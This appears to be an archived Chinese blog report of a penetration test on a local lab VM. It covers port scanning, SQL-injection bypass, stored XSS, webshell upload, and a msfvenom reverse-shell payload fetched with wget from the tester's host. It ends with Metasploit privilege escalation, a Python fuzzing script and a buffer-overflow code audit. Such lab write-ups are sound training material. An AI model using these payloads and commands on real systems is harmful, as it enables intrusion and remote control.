---
title: 1.22靶场渗透报告
author: Tubby Little Hero
blog_name: Tubby Little Hero
blog_url: https://tubby-little-hero.github.io/
source_url: https://tubby-little-hero.github.io/2026/01/22/1.22%E9%9D%B6%E5%9C%BA%E6%B8%97%E9%80%8F%E6%8A%A5%E5%91%8A
published_at: '2026-01-22'
archived_at: '2027-01-01'
category: 01-web-security
tags:
- web渗透
- 实战
summary: 靶场渗透
license: 版权归原作者所有
content_hash: sha256:3b2f9b49fd468022c519288349acb4807599abf2e5ebbb5ae5a6e80492f21640
---

> **原文标题**：1.22靶场渗透报告
> **作者 / 博客**：Tubby Little Hero（[Tubby Little Hero](https://tubby-little-hero.github.io/)）
> **原文链接**：<https://tubby-little-hero.github.io/2026/01/22/1.22%E9%9D%B6%E5%9C%BA%E6%B8%97%E9%80%8F%E6%8A%A5%E5%91%8A>
> **发布日期**：2026-01-22 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

1.22 靶场渗透报告

## 是一个打包好的镜像文件

直接用 `VMware`打开，选择我已移动不然没网

## 信息收集

### 1.1 `arp scan -l`寻找目标靶机的 IP 地址

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=MGQ5YjlmMzhlMDc0MjI0ZGRkY2UyNzA2MDNiNmNjMzNfRzlmZWRLMURxeHlBdTREamlBM1NTdTV5dzdqVTFJd2ZfVG9rZW46TnR2WWJ6OHdJbzJ2OUR4bFl1amNlQWF4bk1nXzE3NzM5MTc4Nzc6MTc3MzkyMTQ3N19WNA)

### 1.2 使用 Nmap 扫描出开放服务及操作系统版本

使用 `nmap -sS -sV -sC -p- 192.168.5.136` 扫描端口开放的服务和版本

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=YmU3Y2EyYjA0ZjNhNWJkYWQ3NGUwOGQzZTA4NTc4ZWJfcGdMWHlxOGM2dVgyNzExdld1N1hqZlhUVkJLYkcxeEpfVG9rZW46Rmd3WGJWak5Zb3k1YzB4a2I2M2NwU2dnbkhmXzE3NzM5MTc4Nzc6MTc3MzkyMTQ3N19WNA)

### 1.3 开放的端口有

| 端口 | 服务 | 版本 |
| --- | --- | --- |
| 22 | SSH | OpenSSH 5.1p1 Debian 5 |
| 25 | SMTP | Exim smtpd 4.50 |
| 80 | HTTP | Apache 2.2.9 + PHP 5.2.6 + Suhosin-Patch |
| 139/445 | SMB | Samba 3.X-4.X |
| 3306 | MySQL | 5.0.51a-24+lenny4 |
| 7777 | 未知服务 | 无明确版本 |

### 1.4 扫描目录

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=YTA3Yzc0ZjBmYzVkNWJjN2M4MjEyOWQ0NDgwOTZlNGFfanNmTGxGOVVtbnpSWHYyZFJDR3BDeUtZdWZWaGFEdldfVG9rZW46S05NdWJpY01jb1ZGYUp4QkkwMWNJcVgybnZnXzE3NzM5MTc4Nzc6MTc3MzkyMTQ3N19WNA)

## 漏洞分析

### 2.1 ssh弱口令爆破

先自己写了一个用户名的字典`echo -e "root\nadmin\ndebian\nwww-data\nmysql" > /tmp/debian_users.txt`

再用`hydra`暴力破解 `hydra -L /tmp/debian_users.txt -P /usr/share/wordlists/rockyou.txt -t 4 192.168.5.136 ssh`

但是这个 ssh 版本太老了所以没有成功

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=ODZkZWVhYzQxODdjZDE1NTQ1OWZmOWQwNzBiODMyMGFfTUhXd0FVbk5UaDlidGtQb0FOZldVem0xNTdybHVFTFFfVG9rZW46SkxpNGJaZTBUb3BSWXN4OUJ1UmNFUHFQbm1oXzE3NzM5MTc4Nzc6MTc3MzkyMTQ3N19WNA)

### 2.2 80端口 <http://192.168.5.136/admin/post.php> 的 sql 注入

#### 2.2.1注入点在 `username`（sql 1 ）

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=ODAyNzU0ZTIxNDlhNTA2NjIzNzE3NGVkMGU0ZGVkMjlfRXhLQlp1d1VjdFlsMUdUOEpHVDRHcUVHRVRtVFRzTG1fVG9rZW46R29uZmJSajhrbzJaYmZ4UW12bWNRUGQ2bjRiXzE3NzM5MTc4Nzc6MTc3MzkyMTQ3N19WNA)

输入 ‘ 尝试闭合发现报错

说明存在 sql 注入

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=NTM0NThlNjFiMjVjY2Y5ZTEyNzcxNDM5NTYyYjQyMWFfdXFTNWFiaWxiRjVmU2xlaTgzVnlYWjl5bUtHQzVSVVVfVG9rZW46R090NWJpamFzb3VCMDR4bjZOYmNTaE1IbkJmXzE3NzM5MTc4Nzc6MTc3MzkyMTQ3N19WNA)

而且 `url`中没有回显，是 post 传参

使用 `burpsuit`抓包

发现传的参数有好几个：

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=ZmNhNTk5MDNlMTMwOTQzZTU1YmUxYjVjMWEwNGViZWRfdm5rQ2h1OE1ROW9zVmhWZGR6NDZ2RnV5ZHAwTXdVSWtfVG9rZW46RjBENWI4dTRSb1IydUV4Z3BsMWNJdHpVbmFkXzE3NzM5MTc4Nzc6MTc3MzkyMTQ3N19WNA)

把这个请求包保存到 `flag.txt` 文件中

使用 `sqlmap` 测试 `username` `sqlmap -r flag.txt -p username`

发现存在布尔盲注和时间盲注

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=ZTExZDY2MTA4ZmFhNDcxZGJkYTY3ZGRlZGMxOGQ2YjdfSFc5Mk5sYnUxQnV3RnM5b0JZQnhTRjQzZU5DeThhQVBfVG9rZW46RmtUcmJpTGhUb2VYQUV4NUR2SmN5OHZYbmJKXzE3NzM5MTc4Nzc6MTc3MzkyMTQ3N19WNA)

尝试脱库

```
sqlmap -r flag.txt -p username --dbs
```

但是失败了可能权限不够，或者盲注连接失败

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=YmYzMjM3YzEyM2M3OGY2ZTgyNDdjMjVlMzVmNGYxYjVfb3hsNW1OQzdvdEJwWUhVY0hnNzVaQ0RwRlFERDRtRnhfVG9rZW46S1lKNWJaR1VFb2w2VHl4WW1HZWNRT2w2bklnXzE3NzM5MTc4Nzc6MTc3MzkyMTQ3N19WNA)

#### 2.2.1 注入点在 password（sql 2 ）

使用 `sqlmap` 测试 `username` `sqlmap -r flag.txt -p password`

发现存在时间盲注

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=YjFiNDA1YjgwYzRhMTk5MDc0OWRlMjViYzM2ZjJkYTlfekVIODdvY0VESHVKN0NZT0IyWEtvaHNqdzVtQnVtcFZfVG9rZW46QVRpamJRMFdlb1FuZGp4bldsd2NQTjVrbk1iXzE3NzM5MTc4Nzc6MTc3MzkyMTQ3N19WNA)

尝试脱库

```
sqlmap -r flag.txt -p password --dbs
```

但是失败了可能权限不够，或者盲注连接失败

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=MDNhN2QxMTY4MDA4MTE5M2VhZDdiZjRmZjM3NzYyZjdfWFRETHZ0cTNBbk9jbGhMQnVDTGFYaHUyZXA5QUNRQkNfVG9rZW46VmlPWWJSMlY2b0pDeFp4U2lMcGNJckt6bjlkXzE3NzM5MTc4Nzc6MTc3MzkyMTQ3N19WNA)

### 2.3 80端口 <http://192.168.5.136/admin/profile.php> 的 sql 注入

#### 2.3.1注入点在 `username`（sql 3 ）

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=MmJiZjI1YWQzMTk2MjM0NGJkY2M3ZGNjZTUzZDhkM2VfMkN3eU10a3lpVHFNNUU1NTJzOUJ1OGFiTmdER2dDN1pfVG9rZW46SXc1emJ3UGx3b0tCSmh4T0lEQWM2RzhJbjAyXzE3NzM5MTc4Nzc6MTc3MzkyMTQ3N19WNA)

输入 ‘ 尝试闭合发现报错

说明存在 sql 注入

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=MjZkZWEwODQxOTZkZDRiYjVjZDE3NWNiMzNkYmEwZWRfMFRUZTd2amUwb3Z2dzdwM3FTVnlIU1FQNEE1bUZIeWtfVG9rZW46U0R4UWJxOUlZb09qdnZ4eXJ2SGN4b1VPbkJoXzE3NzM5MTc4Nzc6MTc3MzkyMTQ3N19WNA)

而且 `url`中没有回显，是 post 传参

使用 `burpsuit`抓包

发现传的参数有好几个：

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=ZDdjNDJlNzk2YWJlOTY2ZjNmODVjM2FiMDJhNTEyN2FfQ0tQVzBTRHV1M3JiVTJvSDJwT1Q0dngzemt4aTQ4SmpfVG9rZW46RmptZWJ3TUNXb2d1TTJ4d3Zxa2MyNXRUblRiXzE3NzM5MTc4Nzc6MTc3MzkyMTQ3N19WNA)

把这个请求包保存到 `flag.txt` 文件中

使用 `sqlmap` 测试 `username` `sqlmap -r flag.txt -p username`

发现存在布尔盲注和时间盲注

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=Y2MxMzRmZjY4YTk0ZjMwNTRjMjYwODk2NWM3MjFiNTJfTG9OU1kxd2JPTmJmZTM1V1RmTWxnZG1DUlphZFVieUVfVG9rZW46VmxWRGIycUJOb2JEWm94dmxhWGNTVGlkblYwXzE3NzM5MTc4Nzc6MTc3MzkyMTQ3N19WNA)

尝试脱库

```
sqlmap -r flag.txt -p username --dbs
```

但是失败了可能权限不够，或者盲注连接失败

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=ZTIxMzRlMzM3YzFhNWE4MjhkZGI4YzQ2MTk2NWY4MmFfb1RNaHZQenFBb2ZmMzR3Wnp0dEhQdm9QQm9QZUEybjlfVG9rZW46UE1HR2JqM1BIb3ZhNEx4U21GdmNlRkZ3bnF5XzE3NzM5MTc4Nzc6MTc3MzkyMTQ3N19WNA)

#### 2.3.2 注入点在 password （sql 4 ）

使用 `sqlmap` 测试 `username` `sqlmap -r flag.txt -p password`

发现存在时间盲注

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=OWRlNGRjZDdlNmE1MTdjMTRlNzllM2I4M2RkZmUxNDlfT3lEaFRRdWVQdHd5TDFTbE9vMlV5MFBMaXZzUTRVa3dfVG9rZW46TUtCVmI1MEFNbzJpTzV4b1lQYmNuc2l2bjFiXzE3NzM5MTc4Nzc6MTc3MzkyMTQ3N19WNA)

尝试脱库

```
sqlmap -r flag.txt -p password --dbs
```

但是失败了可能权限不够，或者盲注连接失败

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=MjE5MTUyOWEwN2IxNGQ1NDNkYTEyNTExMjE1MmU0MjBfTWtFUUtycXVBQ0hIeUpHWk1xZEVyU0FxeGltODNkblJfVG9rZW46TVhrU2JZc0RFb2psOEl4MUlES2NEc0RJbk1iXzE3NzM5MTc4Nzc6MTc3MzkyMTQ3N19WNA)

### 2.4 80端口 <http://192.168.5.136/view> 的sql注入

这个页面回显有问题

说是缺少 id

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=MDY4OGFhMTljMzFkMDRjZTI1NGY4ZmU1ODMzNTdlZGRfVDNiMXd6d0RrUFFsZjl4RWx4TVFDbjcwWkNXNERKbnpfVG9rZW46WXNlZGJBQTQ1b2NGdWx4ZTZOVGMzMkhSbkFoXzE3NzM5MTc4Nzc6MTc3MzkyMTQ3N19WNA)

加上 id

明显是一个 get 请求的 sql 注入

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=NmNhZWMwNDFkNjA5OWRiMWIxYTc0YjVkZDUxMDk2OTVfMDl0bzB0eG1FR1JWcHlaVVc0Z3EwdDFkS0JoSEhXdXNfVG9rZW46QjdiQmJJazJwb25Sb0F4QmpTSmNaN2M4bk1iXzE3NzM5MTc4Nzc6MTc3MzkyMTQ3N19WNA)

### 2.4 sql注入万能密码

既然无法脱库，那就利用注入点使用万能密码，登录进去完成这个表单的功能

```javascript
Username = admin
Password = ' OR '1'='1' #
```

成功登录

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=ZGYyODQ3MjYyZGNiOWRmNTk2NmUyNDcwNDBiNjMxMTVfWnU0WXpEUEdZZ1pRbWhHM21FOFB4cjNmZkxrUkJkRjBfVG9rZW46S1ZLdWJsaDhYbzVhU1R4SEt2NWNQUHJRbkdxXzE3NzM5MTc4Nzc6MTc3MzkyMTQ3N19WNA)

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=NzhjM2M5YTk2MGU1MWYzMDYxYjFmMmYzOTBjNmU4YjdfYmF5SGZDVlF5am9iOG4xaVpKdWZ2eEJsd3lJeEdwWDVfVG9rZW46VlVTc2JqaFhOb293NnJ4NFJ3S2NhWm9zbnViXzE3NzM5MTc4Nzc6MTc3MzkyMTQ3N19WNA)

### 2.5 xss

#### 存储型xss（1）

在登录的时候在 body 里面加入 xss 恶意代码

```javascript
<script>alert(1)</script>
```

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=NWQzMjRlMGFhYWQwMzdkZjczM2M4Y2UzNWNmZDE4NDZfZVFmUG1ta0g1MDhHN1RiOEtXQXp2STZHbU1ITk1mZmdfVG9rZW46TXd2MWJjQW5zbzRJQ3F4Nk9VOWMwMDBzblBkXzE3NzM5MTc4Nzc6MTc3MzkyMTQ3N19WNA)

回到 `http://192.168.5.136/myblog.php` 这个页面就会出现 弹窗

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=ZWE0NDBhNWVlMTI4ZjRmNWM1YjEwOGQ2NjZlMDNkYjFfN29jeDRmblBjd2hHbDZZdmpMSnZ6RzladlozZTh3MkNfVG9rZW46UEZhVmJROThNb1NFVVd4d0pUZWNJTlRXbjdiXzE3NzM5MTc4Nzc6MTc3MzkyMTQ3N19WNA)

#### 存储型xss（2）

在另一个登录页面同样这样执行

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=ZmQ0OTQ5Yjk0OTU0OWE2NDI5NmE1MTI1YjNmZDRjZGVfU2tNM0p1WkZaZHZrU05JelRCZXNGWnhXdHVGeEtUN0RfVG9rZW46SFRieWJ4dGxzb0d6YW54SGd5R2NxT3lWbnloXzE3NzM5MTc4Nzc6MTc3MzkyMTQ3N19WNA)

回到 `http://192.168.5.136/myblog.php` 这个页面就会出现 弹窗

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=YjkyYmZlOTRmNDU3MmU5NTZmNjhiN2NhNWQ1ODE3ZjdfZDZ0UlpnZ3AzVEo0QzJJVGhoM2IzQ01CYUlYd2xJa1BfVG9rZW46RG9Za2JIRFhQb283alZ4Szg4emNJbFVJbjJiXzE3NzM5MTc4Nzc6MTc3MzkyMTQ3N19WNA)

### 2.6 **SMB 服务（139/445）SMB 允许 guest 匿名访问**

报告显示 **SMB 允许 guest 匿名访问**，且 Samba 版本老旧，这是最高优先级目标：

**第一步：枚举共享目录**

```
smbclient -L //192.168.5.136 -N  # -N 表示无需密码
```

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=ODMyYTczYTNlOGEwMzMwNWVjY2E3YWFhNDYyNDMxNGFfMlR1cW94dXNXNDZpTEVVeVMxNVFsN1BYT1hUR0FDZWRfVG9rZW46S1licWI3MTBBb2pYN0p4OWo2YWN0bExqbndjXzE3NzM5MTc4Nzc6MTc3MzkyMTQ3N19WNA)

这两个文件用处不大

### RCE （新增加）

```
http://192.168.5.136/admin/profile.php
```

里面有隐藏参数，可以传文件到``` http://192.168.5.136/profile``s ``` 这里面

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=MDg4MjAzZTM4MjgxZWMwODBjNWQxNjc3NzU0NWQ0YzdfbWlGcjJaYzBwbTZERFB4RmNCS3BSOVJsNU1EN2RoQU1fVG9rZW46Q2dRZmI0OE03b0VTRXd4SHNadWNDNVdlblJkXzE3NzM5MTc4Nzc6MTc3MzkyMTQ3N19WNA)

用万能密码绕过，抓包看看

可以传文件 后缀也是自己可以改的

传一个一句话木马的 webshell

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=M2M5Y2VmYTY5MjM2YWU4Y2ZmNzI5MTMzNDhiNmNiNGZfeEdFSW83cmRVd25ZOWhScVBkamtxd0xJQkwzRHZPZGdfVG9rZW46SXNHWWIwMTNHb1d2eDl4OUNwUGNUdlB3bkU4XzE3NzM5MTc4Nzc6MTc3MzkyMTQ3N19WNA)

发现这个参数就是上传文件的

我们传一个一句话木马的 webshell 文件

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=Yjg0YmQ3ZWY3ZmIxN2VlNTg1NWVkOTk5YTY0Y2JiOWRfcllId3lVc3RUV3pUekxXb3E2WlF4ZXhkN3RGamhrQm9fVG9rZW46Rm13OWJJMlpnb0xxU3Z4amNHS2NVQlB4bmNlXzE3NzM5MTc4Nzc6MTc3MzkyMTQ3N19WNA)

用蚁剑去连接

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=NDAwY2FkYjgwMzA2N2E3YWFiNzU4NzYwMzljMTcyMTlfZmVBNE9PdEJ3UDhkMTBYME1BcXVoUGU0ZjZ5dWhlb2JfVG9rZW46WWFXSWJmNFdHbzVlbmh4Qzl1RWNOUTdSblhjXzE3NzM5MTc4Nzc6MTc3MzkyMTQ3N19WNA)

查看内核版本，内核渗透

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=ZTYzYTZmZGQ5NGFmNDk0ZTllMDBmYmE4Mjk1MTVkYmJfU0hDWVlVSnVHbHpaRzNCSEFTT2hQV1F6cmNJVUdKTFVfVG9rZW46SzRyeGJ2dHQ1b2EwalR4TERObmNmU0hnbkhiXzE3NzM5MTc4Nzc6MTc3MzkyMTQ3N19WNA)

使用`msfconsole` 模块的 `linux/x86/meterpreter/reverse_tcp` 获取一个脚本文件

```javascript
msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=192.168.202.128 LPORT=4444 -f elf -o exp.elf
```

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=OTAyNGNjM2M5MmQzYjBiODJlMzE5NmUwMmMxYmI5ODNfNWhzU3VsOEZCRUVxRGxadHdNOWxZS1VGVThKRmJGbmxfVG9rZW46WDlOTmJIdlZab29hNVh4R29rNGNKMGFYblZlXzE3NzM5MTc4Nzc6MTc3MzkyMTQ3N19WNA)

开启 HTTP 协议，把木马文件传到目标靶机

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=MjU4OTMzNTgwMzVjY2I2Mzg0NzU1MTNlNWQwOWIzMGFfQUtIWHB2UmZkcTZNbUJsWlU0RjJ4a0JlazZrZjZoRHFfVG9rZW46SGVjRGI5N3Zzb2t3WHV4cE9QOWNHZ04xbmtlXzE3NzM5MTc4Nzc6MTc3MzkyMTQ3N19WNA)

在靶机终端用 ``` wget ``http://192.168.5.130:7894/exp.elf ``` 获取

再用 `chmod + x exp.elf` 赋予更高的权限，确保能正常的执行

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=ZjgwYmYwMDc1YWRmYTJmMzMyODEzZDJiYjI3YzhkODNfY29nS3JjZnl6bmpuMGM3d2ptSVh4OHhZaXFIVlJPUVdfVG9rZW46RDBpcmJLSlZxb1Z3ZVB4T0daUmNiUU1BbmplXzE3NzM5MTc4Nzc6MTc3MzkyMTQ3N19WNA)

在 `msfconsole` 中监听

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=NTEwNTk4NmRjYzQ2MjU4ZjdhNDYyMzQyYTJlMzBkMWJfSk5HTzB1dUVLeU1rTEtyZkI4N2RRUzJSejlvTzY3RVlfVG9rZW46UURjR2JZSld5b3ZjaTR4THVZVmN3VVlRbmxlXzE3NzM5MTc4Nzc6MTc3MzkyMTQ3N19WNA)

### 提权（新增加）

先保存这个会话`ctrl+z`

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=YTA3N2NmMjY4YzBkODAzN2QzZmU4NjM1NzM1ZTk0MGNfMGRUcmdKZmtGaTNTV3diZ01hUWxrRGJ1NGhQZUVzRlJfVG9rZW46VkVNeWJYeGNpb1piVGJ4QjVCemNlS25jbmVZXzE3NzM5MTc4Nzc6MTc3MzkyMTQ3N19WNA)

用 `msfconsole` 自带的后渗透模块提权 `use post/multi/recon/local_exploit_suggester`

需要的参数是会话

我们查看会话是否还在

然后设置参数运行

运行结果中第三个百分百成功

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=MzgxZGEyMWJhZjEyMmZhYjJkY2Q5ZjMwYjBkZDA0NDlfYndPWXBiUGZLVGtmaUhGTGRNR1A3eDNaOWxBWWhVdk1fVG9rZW46RW5LY2JUUGhKb2NPcmZ4bUFpdWNWa1FIblVlXzE3NzM5MTc4Nzc6MTc3MzkyMTQ3N19WNA)

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=ZGY5Y2FhNmU0MjcwNmM5YWVjYWU5M2Q3MzQ1ZTI1ZjJfaHJRRWRLR3RGWkFxZVZiYmNBenhIMjVySE9seEMyTVJfVG9rZW46TDJQbmJ2Z01Hb0RWSXB4T3hMQWNrTHQ2bkxoXzE3NzM5MTc4Nzc6MTc3MzkyMTQ3N19WNA)

use 它然后执行

设置参数，注意 端口一定要换，因为我们的4444 端口已经被占用了

提权成功

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=ZDk2NjUzMzlmNWFjM2YxNWZlMTE3ZTZkYzcxMmI3NTJfcmNYMW11em9obng1VzNMVkpvY1NLRU9DV0YzRWVVTXdfVG9rZW46THlOMmJ1dHF6bzJkNEp4aUw0cGM5eElnbkdlXzE3NzM5MTc4Nzc6MTc3MzkyMTQ3N19WNA)

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=M2RjZjc0M2YxMjQyMGI1YzkyOTc2ZjU1NGJjMTIzMTBfclF6ZVY3U09HWURkYWNUTlduNEdkSHRzNTBBdXFHd1NfVG9rZW46Tkk3VGJFWXNrb1FaaXB4bDkyYWNCVUVsbm9mXzE3NzM5MTc4Nzc6MTc3MzkyMTQ3N19WNA)

### 2.7 7777可疑端口，可能存在 缓冲区溢出

尝试 **协议模糊测试**

```
nc 192.168.5.136 7777
```

发现可以输入东西并且会有回显

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=MTY3NTFmZGRjM2MwMzk3OTQ5M2E2Y2ZlNDQ5YzJiNzJfbzJqQUhXRGFEY0pWRkVFUVVKdHp5NE55V0hOZ0RFNDNfVG9rZW46UjJGVWJKSjZjb1BJV3Z4NnRKTGNGRk84bnVjXzE3NzM5MTc4Nzc6MTc3MzkyMTQ3N19WNA)

#### 先怀疑可能可以执行代码

输入 `cmd = ls`

发现只是单纯读取了输入

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=ZmMzYzc5YjA2OThiYWJlODk4OGNlZTAwNjhiNGMwNzlfUjlMTGNyTFo4NGFOZXRHZ3ZybzZ1RlpVazJwbVhNUGtfVG9rZW46RFgwRWI1QTBDb0lveWx4RU81OGNYSUp4bnQyXzE3NzM5MTc4Nzc6MTc3MzkyMTQ3N19WNA)

#### 再尝试缓冲区溢出

一直传很多数据

一直到 100000 个A 的时候出现报错

但是只是客户让客户端崩溃，属于 DDOS 攻击

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=Mzg3MTRhOWNlOGQyYWNkYzFhMzc4MGMwZTZhM2Q1MTRfeWd0akhJMlFvbGlINnZUU2JBUlJZRG5VNHNxYXJMYUdfVG9rZW46QnREZGJ5aG8zb3JBYUJ4UExyQmM2ZTRzbm5oXzE3NzM5MTc4Nzc6MTc3MzkyMTQ3N19WNA)

写一个脚本递增的去输入数据

```python
import socket,time,sys
mystr = "A"
i=1
while True:
    try:
        client = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        client.connect(("192.168.5.136", 7777))
        msg = (mystr*100*i).encode('utf-8')
        client.send(msg)
        print("[+]"+str(i*100)+"个字节已发送")
        i+=1
        client.close()
        time.sleep(3)
    except:
        print("连接终止")
        sys.exit()
```

结果它把数据分段传输了

做了限制

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=MjQ2ZWJjNzg4ZDljYzM5MGVkYWFmOGI4NTY2YTM3YzRfUm9KZTh4WTNSSVplOHdCNmNHWHEzemNBcWRoM3hBMXJfVG9rZW46VkZFUWJEYmRZb0RUTkt4UVFEc2NyeW43blpmXzE3NzM5MTc4Nzc6MTc3MzkyMTQ3N19WNA)

### 2.8 敏感文件泄露

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=N2UwNDBiYmVhZTBiYTczZmJmOGQ0YjgyOTQ0MzliMmVfbG5ualJMRlNOS0RIblJJUXFGYVRIMlVPbHJpMlFvS2lfVG9rZW46SnpGSGI1a0Qzb0JFY0t4OE01WWNBcEZSbnQzXzE3NzM5MTc4Nzc6MTc3MzkyMTQ3N19WNA)

扫描的目录有一个``` http://192.168.5.136/repo/`` ```  里面有一个

[buffd.c](http://192.168.5.136/repo/buffd.c)

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=OGJiMjA4ZGM3Y2Y4MmM1MDYzNjlhMjNmODRlZTQwN2FfakE5dUh5MmpLY2c4ZlRsbGM2TFlTdnlncmVaWVZxUmNfVG9rZW46RmdLWWJsTkVib1pobFp4c05LNmNueVdGblJ1XzE3NzM5MTc4Nzc6MTc3MzkyMTQ3N19WNA)

### 2.9 代码审计

对这个.c 文件源码做审计

#### 缓冲区溢出漏洞（高危）

##### 1. `vulnerable` 函数中的栈缓冲区溢出

```
void vulnerable(char *net_buffer){char local_buffer[120];strcpy(local_buffer, net_buffer); // 核心漏洞点return;}
```

- **问题根源**：`strcpy` 是不安全的字符串拷贝函数，不会检查目标缓冲区（`local_buffer`，长度 120 字节）和源缓冲区（`net_buffer`，长度 2048 字节）的长度。当 `net_buffer` 中接收的网络数据超过 120 字节时，会覆盖 `local_buffer` 所在的栈空间（包括栈帧、返回地址等）。
- **危害**：攻击者可构造超长输入覆盖栈上的返回地址，执行任意代码（如获取服务器权限、植入恶意程序）。

1. ##### 其他字符串操作的溢出风险

```
strcpy(out_buffer, "RECV: ");strcat(out_buffer, net_buffer);
```

`out_buffer` 仅 20 字节，`strcpy + strcat` 组合未检查总长度：若 `net_buffer` 内容过长，会导致 `out_buffer` 溢出，破坏相邻内存。

#### 二、内存操作不规范

1. ##### 内存初始化长度错误

```
memset(net_buffer, 0, 1024);
```

`net_buffer` 定义为 `char net_buffer[2048];`，但 `memset` 仅初始化前 1024 字节，剩余 1024 字节未初始化，可能包含随机内存数据，存在信息泄露风险。

##### 2. `recv` 返回值未校验

```
if (recv(new_fd, net_buffer, 1024, 0))
```

`recv` 的返回值规则：

- 成功：返回接收的字节数；
- 失败：返回 `-1`；
- 连接关闭：返回 `0`。当前代码仅判断 “非 0”，若 `recv` 返回 `-1`（接收失败），仍会执行 `vulnerable(net_buffer)`，可能使用无效的 `net_buffer` 数据触发异常
